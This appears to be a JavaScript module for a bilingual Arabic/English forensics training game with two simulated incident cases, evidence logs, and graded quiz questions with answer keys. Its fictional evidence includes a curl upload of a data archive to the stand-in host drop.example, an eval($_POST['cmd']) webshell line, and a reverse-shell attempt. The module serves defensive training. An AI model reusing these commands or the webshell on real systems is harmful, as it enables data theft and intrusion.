import { el, clearElement } from '../core/dom.js';
import { createIcon, refreshIcons } from '../core/icons.js';
import { getProgress, saveProgress, grantUniqueReward, syncSha256Hex } from '../core/dataStore.js';

const FORENSIC_CASES = [
  {
    id: 'dfir-1',
    code: 'DFIR-2026-01',
    difficulty: 'medium',
    xp: 70,
    ar: {
      title: 'القضية 01: تسريب بيانات عبر حساب موظف ليلاً',
      diffLabel: 'متوسط',
      brief: 'اشتبهت الإدارة في تسريب ملف العملاء من خادم الملفات بعد منتصف الليل. افحص السجلات والأدلة الرقمية واربط الخيوط لتحديد المهاجم ونقطة التسريب.',
      diffNote: 'استخدم الأدلة المعروضة في التبويبات وعلّم على الأدلة المشبوهة لإضافتها للخط الزمني.'
    },
    en: {
      title: 'Case 01: Midnight Customer Database Exfiltration',
      diffLabel: 'Medium',
      brief: 'Management suspects customer records were exfiltrated after midnight. Inspect logs, metadata, auth, and network records to reconstruct the incident.',
      diffNote: 'Switch between evidence tabs below and pin suspicious artifacts to build your timeline.'
    },
    evidenceTabs: [
      {
        id: 'auth',
        icon: 'user',
        ar: 'سجلات الدخول',
        en: 'Auth Records',
        items: [
          { id: 'ev-a1', suspicious: false, time: '22:15:04', tag: 'AUTH_OK', text: 'user=m.tarek | src=10.10.2.15 | method=MFA_TOTP (Normal shift)' },
          { id: 'ev-a2', suspicious: true, time: '01:42:18', tag: 'AUTH_FAIL', text: 'user=k.salem | src=198.51.100.88 | 34 failed SSH logins before success' },
          { id: 'ev-a3', suspicious: true, time: '01:43:05', tag: 'PRIV_ESC', text: 'user=k.salem | sudo su -> accessed /srv/finance/customers_export.csv' }
        ]
      },
      {
        id: 'files',
        icon: 'file-text',
        ar: 'بيانات الملفات',
        en: 'File Metadata',
        items: [
          { id: 'ev-f1', suspicious: false, time: '14:00:00', tag: 'REGULAR', text: 'report_q2.pdf | Owner: m.tarek | Size: 1.2 MB | Path: /srv/docs/' },
          { id: 'ev-f2', suspicious: true, time: '01:45:12', tag: 'ARCHIVE', text: 'dump_0145.tar.gz | Owner: k.salem | Size: 42.8 MB | Path: /tmp/.cache_export/' },
          { id: 'ev-f3', suspicious: true, time: '01:45:14', tag: 'SHA-256', text: `SHA256(dump_0145.tar.gz) = ${syncSha256Hex('FORENSIC_DUMP_0145').slice(0, 28)}...` }
        ]
      },
      {
        id: 'logs',
        icon: 'terminal',
        ar: 'سجلات النظام',
        en: 'System Logs',
        items: [
          { id: 'ev-s1', suspicious: false, time: '01:00:00', tag: 'CRON', text: 'systemd[1]: Daily logrotate completed cleanly' },
          { id: 'ev-s2', suspicious: true, time: '01:46:02', tag: 'AUDITD', text: 'EXECVE cmd="curl -T /tmp/.cache_export/dump_0145.tar.gz https://drop.example/in"' },
          { id: 'ev-s3', suspicious: true, time: '01:46:40', tag: 'TAMPER', text: 'user=k.salem attempted: history -c (auditd preserved raw command)' }
        ]
      },
      {
        id: 'network',
        icon: 'network',
        ar: 'نشاط الشبكة',
        en: 'Network Records',
        items: [
          { id: 'ev-n1', suspicious: false, time: '01:30:10', tag: 'DNS', text: '10.10.2.5 -> 10.10.0.53:53 | Query: updates.ubuntu.internal' },
          { id: 'ev-n2', suspicious: true, time: '01:46:03', tag: 'EGRESS', text: '10.10.4.22 -> 203.0.113.99:443 (drop.example) | Outbound: 42.8 MB' }
        ]
      }
    ],
    questions: [
      {
        key: 'account',
        qAr: 'ما الحساب المخترَق الذي استُخدم في سحب البيانات؟',
        qEn: 'Which compromised account was used to stage and exfiltrate the data?',
        optionsAr: ['m.tarek', 'k.salem', 'systemd'],
        optionsEn: ['m.tarek', 'k.salem', 'systemd'],
        correct: 1
      },
      {
        key: 'staging',
        qAr: 'أين تم تجميع ملف البيانات المضغوط قبل تهريبه للخارج؟',
        qEn: 'Where was the compressed archive staged prior to exfiltration?',
        optionsAr: ['/srv/docs/report_q2.pdf', '/tmp/.cache_export/dump_0145.tar.gz', '/var/log/cron'],
        optionsEn: ['/srv/docs/report_q2.pdf', '/tmp/.cache_export/dump_0145.tar.gz', '/var/log/cron'],
        correct: 1
      },
      {
        key: 'method',
        qAr: 'كيف تم تهريب الملف خارج الشبكة؟',
        qEn: 'How was the archive exfiltrated outside the corporate network?',
        optionsAr: ['عبر أداة curl إلى الخادم الخارجي drop.example (203.0.113.99)', 'عبر طباعة الورق', 'لم يخرج أي ملف من السيرفر'],
        optionsEn: ['Uploaded via curl to external host drop.example (203.0.113.99)', 'Printed locally', 'No file left the server'],
        correct: 0
      }
    ],
    summaryAr: 'نجح المحقق في ربط دخول k.salem المشبوه (01:42) ← تجميع الأرشيف في /tmp/.cache_export/ ← التهريب عبر curl إلى 203.0.113.99 (01:46).',
    summaryEn: 'Successfully correlated k.salem brute-force login (01:42) -> archive staging in /tmp/.cache_export/ -> curl upload to 203.0.113.99 (01:46).'
  },
  {
    id: 'dfir-2',
    code: 'DFIR-2026-02',
    difficulty: 'hard',
    xp: 90,
    ar: {
      title: 'القضية 02: اختراق خادم الويب وزرع Webshell',
      diffLabel: 'صعب',
      brief: 'تلقى فريق الأمن بلاغًا عن تنفيذ أوامر غريبة من خادم الويب العام (www-data). تتبّع الأدلة لتحديد الثغرة التي دخل منها المهاجم والملف الخبيث المزروع.',
      diffNote: 'قارن توقيت طلبات الويب مع تواريخ إنشاء الملفات في المجلد العام.'
    },
    en: {
      title: 'Case 02: Web Server Compromise & Webshell Drop',
      diffLabel: 'Hard',
      brief: 'Security alerted on anomalous shell commands spawned by www-data. Trace logs, file metadata, and connections to pinpoint the entry point and webshell.',
      diffNote: 'Correlate HTTP upload timestamps with new script creation times.'
    },
    evidenceTabs: [
      {
        id: 'auth',
        icon: 'user',
        ar: 'سجلات الدخول',
        en: 'Auth Records',
        items: [
          { id: 'ev2-a1', suspicious: false, time: '09:00:11', tag: 'SSH_OK', text: 'user=devops_ali | Key auth from 10.20.1.4 (Authorized deploy)' },
          { id: 'ev2-a2', suspicious: true, time: '11:18:45', tag: 'SHELL', text: 'uid=33(www-data) spawned /bin/sh -c "id; uname -a"' }
        ]
      },
      {
        id: 'files',
        icon: 'file-text',
        ar: 'بيانات الملفات',
        en: 'File Metadata',
        items: [
          { id: 'ev2-f1', suspicious: false, time: '09:05:00', tag: 'ASSET', text: 'logo.png | MIME: image/png | Path: /var/www/uploads/logo.png' },
          { id: 'ev2-f2', suspicious: true, time: '11:17:59', tag: 'WEBSHELL', text: 'avatar_cache.php | Created by www-data | Contains: eval($_POST["cmd"])' }
        ]
      },
      {
        id: 'logs',
        icon: 'terminal',
        ar: 'سجلات الويب',
        en: 'Web Logs',
        items: [
          { id: 'ev2-s1', suspicious: false, time: '11:15:20', tag: 'HTTP 200', text: '192.0.2.19 | GET /index.html -> 200 OK' },
          { id: 'ev2-s2', suspicious: true, time: '11:17:58', tag: 'UPLOAD', text: '198.51.100.61 | POST /api/upload (avatar_cache.php) -> 201 Created' },
          { id: 'ev2-s3', suspicious: true, time: '11:18:44', tag: 'EXEC', text: '198.51.100.61 | POST /uploads/avatar_cache.php -> 200 OK' }
        ]
      },
      {
        id: 'network',
        icon: 'network',
        ar: 'نشاط الشبكة',
        en: 'Network Records',
        items: [
          { id: 'ev2-n1', suspicious: true, time: '11:19:02', tag: 'OUTBOUND', text: 'www-data -> 198.51.100.61:9001 | Reverse shell attempt blocked by egress firewall' }
        ]
      }
    ],
    questions: [
      {
        key: 'entry',
        qAr: 'ما نقطة الدخول الأولية التي سمحت للمهاجم بزرع الملف الخبيث؟',
        qEn: 'Which entry point allowed the attacker to drop the malicious script?',
        optionsAr: ['نموذج رفع ملفات غير مقيد (/api/upload) قبل رفع .php', 'كلمة مرور devops_ali', 'تحديث DNS'],
        optionsEn: ['Unrestricted file upload (/api/upload) accepting .php', 'devops_ali SSH key', 'DNS update'],
        correct: 0
      },
      {
        key: 'artifact',
        qAr: 'ما اسم ملف الـ Webshell المزروع على الخادم؟',
        qEn: 'What is the filename of the dropped webshell?',
        optionsAr: ['logo.png', 'avatar_cache.php', 'index.html'],
        optionsEn: ['logo.png', 'avatar_cache.php', 'index.html'],
        correct: 1
      },
      {
        key: 'defense',
        qAr: 'ما الإجراء الدفاعي الجذري لمنع تكرار هذا الاختراق؟',
        qEn: 'Which root-cause defense stops this attack permanently?',
        optionsAr: ['التحقق الصارم من صيغة الملفات (Whitelist) ومنع تنفيذ PHP داخل مجلد /uploads', 'إخفاء شعار الموقع', 'فتح المنفذ 9001'],
        optionsEn: ['Strict file extension/MIME allowlisting and disabling script execution in /uploads', 'Hide site logo', 'Open port 9001'],
        correct: 0
      }
    ],
    summaryAr: 'تم توثيق رفع avatar_cache.php عبر /api/upload في 11:17:58 ← تنفيذ أوامر عبر www-data في 11:18:45 ← صد الاتصال العكسي على 9001.',
    summaryEn: 'Traced upload of avatar_cache.php via /api/upload (11:17:58) -> command exec as www-data (11:18:45) -> blocked reverse shell on :9001.'
  }
];

export function createForensicsRoom({ lang = 'ar', onStateChange } = {}) {
  const isAr = lang === 'ar';
  let activeCaseId = FORENSIC_CASES[0].id;
  let activeEvTab = 'auth';
  const pinnedMap = new Map();
  const notesMap = new Map();
  const answerMap = new Map();
  const submittedSet = new Set();

  const root = el('div', { className: 'fr-root', dir: isAr ? 'rtl' : 'ltr' });

  const getPinnedSet = (caseId) => {
    if (!pinnedMap.has(caseId)) pinnedMap.set(caseId, new Set());
    return pinnedMap.get(caseId);
  };

  const getCaseAnswers = (caseId) => {
    if (!answerMap.has(caseId)) answerMap.set(caseId, {});
    return answerMap.get(caseId);
  };

  const draw = () => {
    clearElement(root);
    const progress = getProgress();
    const solvedIds = progress.forensicsSolved || [];
    const activeCase = FORENSIC_CASES.find((c) => c.id === activeCaseId) || FORENSIC_CASES[0];
    const cInfo = activeCase[lang] || activeCase.ar;
    const pinned = getPinnedSet(activeCase.id);
    const ansObj = getCaseAnswers(activeCase.id);
    const isSubmitted = submittedSet.has(activeCase.id);
    const isCaseDone = solvedIds.includes(activeCase.id);

    const allEvidence = activeCase.evidenceTabs.flatMap((t) => t.items);
    const pinnedList = allEvidence.filter((it) => pinned.has(it.id)).sort((a, b) => a.time.localeCompare(b.time));
    const tabObj = activeCase.evidenceTabs.find((t) => t.id === activeEvTab) || activeCase.evidenceTabs[0];

    const allQuestionsAnswered = activeCase.questions.every((q) => ansObj[q.key] !== undefined);
    const correctQs = activeCase.questions.filter((q) => ansObj[q.key] === q.correct).length;
    const suspiciousTotal = allEvidence.filter((e) => e.suspicious).length;
    const suspiciousPinned = pinnedList.filter((e) => e.suspicious).length;

    root.append(
      // Case Switcher
      el(
        'div',
        { className: 'soc-case-grid', role: 'tablist' },
        FORENSIC_CASES.map((c) => {
          const info = c[lang] || c.ar;
          const active = c.id === activeCase.id;
          const done = solvedIds.includes(c.id);
          return el(
            'button',
            {
              type: 'button',
              role: 'tab',
              'aria-selected': active ? 'true' : 'false',
              className: active ? 'soc-case-card soc-case-card--active' : 'soc-case-card',
              onClick: () => { activeCaseId = c.id; activeEvTab = 'auth'; draw(); }
            },
            el(
              'div',
              { className: 'soc-case-card__top' },
              el('div', { className: 'cluster' }, el('bdi', { dir: 'ltr', className: 'cyber-badge cyber-badge--cyan text-mono' }, c.code), el('span', { className: c.difficulty === 'hard' ? 'cyber-badge cyber-badge--danger' : 'cyber-badge cyber-badge--amber' }, info.diffLabel)),
              el('span', { className: done ? 'cyber-badge cyber-badge--success' : 'cyber-badge cyber-badge--purple' }, done ? (isAr ? 'مغلقة ✓' : 'Closed ✓') : `+${c.xp} XP`)
            ),
            el('strong', { className: 'soc-case-card__title' }, info.title),
            el('span', { className: 'ret-note-text' }, info.brief)
          );
        })
      ),

      // Main Forensics Workspace
      el(
        'div',
        { className: 'fr-grid' },
        // Left: Evidence Locker + Timeline
        el(
          'section',
          { className: 'cyber-card fr-locker-card' },
          el(
            'div',
            { className: 'cyber-card__header' },
            el('div', {}, el('h3', { className: 'ret-section-heading' }, isAr ? 'مخزن الأدلة الرقمية (Read-Only)' : 'Digital Evidence Locker (Read-Only)'), el('p', { className: 'ret-note-text' }, cInfo.diffNote)),
            el('bdi', { dir: 'ltr', className: 'cyber-badge cyber-badge--cyan text-mono' }, `${pinnedList.length} ${isAr ? 'مثبتة' : 'Pinned'}`)
          ),
          el(
            'div',
            { className: 'cluster', role: 'tablist' },
            activeCase.evidenceTabs.map((t) =>
              el(
                'button',
                {
                  type: 'button',
                  role: 'tab',
                  'aria-selected': activeEvTab === t.id ? 'true' : 'false',
                  className: activeEvTab === t.id ? 'cyber-btn cyber-btn--secondary cyber-btn--sm' : 'cyber-btn cyber-btn--ghost cyber-btn--sm',
                  onClick: () => { activeEvTab = t.id; draw(); }
                },
                createIcon(t.icon),
                el('span', {}, isAr ? t.ar : t.en)
              )
            )
          ),
          el(
            'div',
            { className: 'fr-evidence-list', dir: 'ltr' },
            tabObj.items.map((ev) => {
              const isPinned = pinned.has(ev.id);
              return el(
                'div',
                { className: isPinned ? 'fr-evidence-row fr-evidence-row--pinned text-mono' : 'fr-evidence-row text-mono' },
                el('span', { className: 'fr-ev-time' }, ev.time),
                el('span', { className: 'fr-ev-tag' }, ev.tag),
                el('span', { className: 'fr-ev-text' }, ev.text),
                el(
                  'button',
                  {
                    type: 'button',
                    className: isPinned ? 'fr-pin-btn fr-pin-btn--on' : 'fr-pin-btn',
                    onClick: () => {
                      if (isPinned) pinned.delete(ev.id);
                      else pinned.add(ev.id);
                      draw();
                    }
                  },
                  createIcon(isPinned ? 'check' : 'flag'),
                  el('span', {}, isPinned ? (isAr ? 'مثبّت' : 'Pinned') : (isAr ? 'تثبيت' : 'Pin'))
                )
              );
            })
          ),
          el(
            'div',
            { className: 'fr-timeline-box' },
            el('strong', { className: 'ret-section-heading' }, isAr ? 'الخط الزمني للأدلة المثبتة:' : 'Reconstructed Evidence Timeline:'),
            pinnedList.length === 0
              ? el('p', { className: 'ret-note-text' }, isAr ? 'اضغط "تثبيت" بجانب أي دليل مشبوه لترتيبه زمنيًا هنا.' : 'Click "Pin" next to suspicious artifacts to build your timeline here.')
              : el(
                  'div',
                  { className: 'fr-timeline-list', dir: 'ltr' },
                  pinnedList.map((item) =>
                    el('div', { className: 'fr-tl-item text-mono' }, el('span', { className: 'fr-ev-time' }, item.time), el('span', {}, item.text))
                  )
                )
          ),
          el(
            'div',
            { className: 'auth-field' },
            el('span', { className: 'auth-label' }, isAr ? 'ملاحظات المحقق (Investigation Notes):' : 'Investigator Notes:'),
            el('textarea', {
              className: 'chef-textarea',
              rows: 2,
              value: notesMap.get(activeCase.id) || '',
              placeholder: isAr ? 'دوّن استنتاجاتك الأولية هنا...' : 'Record your timeline observations here...',
              onInput: (e) => notesMap.set(activeCase.id, e.target.value)
            })
          )
        ),

        // Right: Investigation Conclusions & Grading
        el(
          'section',
          { className: 'cyber-card fr-report-card' },
          el('div', { className: 'cyber-card__header' }, el('h3', { className: 'ret-section-heading' }, isAr ? 'تقرير نتائج التحقيق' : 'Investigation Findings Report'), isCaseDone ? el('span', { className: 'cyber-badge cyber-badge--success' }, isAr ? 'مكتمل ✓' : 'Solved ✓') : null),
          activeCase.questions.map((q, qIdx) => {
            const picked = ansObj[q.key];
            const opts = isAr ? q.optionsAr : q.optionsEn;
            return el(
              'div',
              { className: 'p2-quiz-q-block' },
              el('strong', { className: 'p2-quiz-q-title' }, `${qIdx + 1}. ${isAr ? q.qAr : q.qEn}`),
              el(
                'div',
                { className: 'p2-quiz-options', style: { gridTemplateColumns: '1fr' } },
                opts.map((optTxt, oIdx) => {
                  let cls = 'p2-quiz-opt';
                  if (isSubmitted) {
                    if (oIdx === q.correct) cls += ' p2-quiz-opt--correct';
                    else if (picked === oIdx) cls += ' p2-quiz-opt--wrong';
                  } else if (picked === oIdx) {
                    cls += ' p2-quiz-opt--selected';
                  }
                  return el(
                    'button',
                    {
                      type: 'button',
                      className: cls,
                      disabled: isSubmitted && correctQs === activeCase.questions.length,
                      onClick: () => { ansObj[q.key] = oIdx; draw(); }
                    },
                    optTxt
                  );
                })
              )
            );
          }),
          el(
            'div',
            { className: 'cluster' },
            el(
              'button',
              {
                type: 'button',
                className: 'cyber-btn cyber-btn--primary ret-btn',
                disabled: !allQuestionsAnswered,
                onClick: () => {
                  submittedSet.add(activeCase.id);
                  if (correctQs === activeCase.questions.length) {
                    const p = getProgress();
                    if (!p.forensicsSolved.includes(activeCase.id)) {
                      p.forensicsSolved.push(activeCase.id);
                      saveProgress(p);
                    }
                    grantUniqueReward({
                      sourceType: 'forensics',
                      sourceId: activeCase.id,
                      actionType: 'ctf',
                      titleAr: `إغلاق قضية تحقيق جنائي: ${activeCase.ar.title}`,
                      titleEn: `Closed Forensics Case: ${activeCase.en.title}`,
                      xpGain: activeCase.xp
                    });
                    if (onStateChange) onStateChange();
                  }
                  draw();
                }
              },
              createIcon('check'),
              el('span', {}, isAr ? 'اعتماد التقرير الجنائي' : 'Submit Forensics Report')
            ),
            isSubmitted && correctQs < activeCase.questions.length
              ? el('button', { type: 'button', className: 'cyber-btn cyber-btn--ghost ret-btn', onClick: () => { submittedSet.delete(activeCase.id); draw(); } }, isAr ? 'تعديل الإجابات' : 'Revise Answers')
              : null
          ),
          isSubmitted
            ? el(
                'div',
                { className: correctQs === activeCase.questions.length ? 'p2-writeup-box' : 'ctf-hint-box', role: 'status' },
                el(
                  'strong',
                  {},
                  correctQs === activeCase.questions.length
                    ? (isAr ? `تقرير دقيق (${correctQs}/${activeCase.questions.length}) · دقة الأدلة المثبتة: ${suspiciousPinned}/${suspiciousTotal} (+${activeCase.xp} XP)` : `Accurate Report (${correctQs}/${activeCase.questions.length}) · Key IOCs Pinned: ${suspiciousPinned}/${suspiciousTotal}`)
                    : (isAr ? `النتيجة: ${correctQs}/${activeCase.questions.length} — راجع الأدلة وأعد التقديم.` : `Scored ${correctQs}/${activeCase.questions.length} — inspect evidence and retry.`)
                ),
                correctQs === activeCase.questions.length
                  ? el('p', { className: 'ret-note-text' }, isAr ? activeCase.summaryAr : activeCase.summaryEn)
                  : null
              )
            : null
        )
      )
    );
    refreshIcons();
  };

  draw();
  return root;
}